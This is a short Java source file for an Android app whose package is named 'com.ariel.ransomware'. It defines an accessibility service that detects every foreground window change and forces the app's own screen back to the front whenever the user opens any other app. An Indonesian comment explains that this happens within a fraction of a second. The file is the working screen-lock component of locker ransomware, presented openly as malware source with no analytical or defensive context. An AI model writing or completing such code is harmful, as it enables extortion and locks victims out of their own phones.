package com.ariel.ransomware;

import android.accessibilityservice.AccessibilityService;
import android.content.Intent;
import android.view.accessibility.AccessibilityEvent;

public class LockService extends AccessibilityService {
    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event.getEventType() == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
            CharSequence packageName = event.getPackageName();
            if (packageName != null && !packageName.equals("com.ariel.ransomware") && !packageName.equals("com.android.systemui")) {
                // Tarik balik ke depan dalam sepersekian detik
                Intent intent = new Intent(this, MainActivity.class);
                intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_REORDER_TO_FRONT | Intent.FLAG_ACTIVITY_CLEAR_TOP);
                startActivity(intent);
            }
        }
    }

    @Override
    public void onInterrupt() {}
}
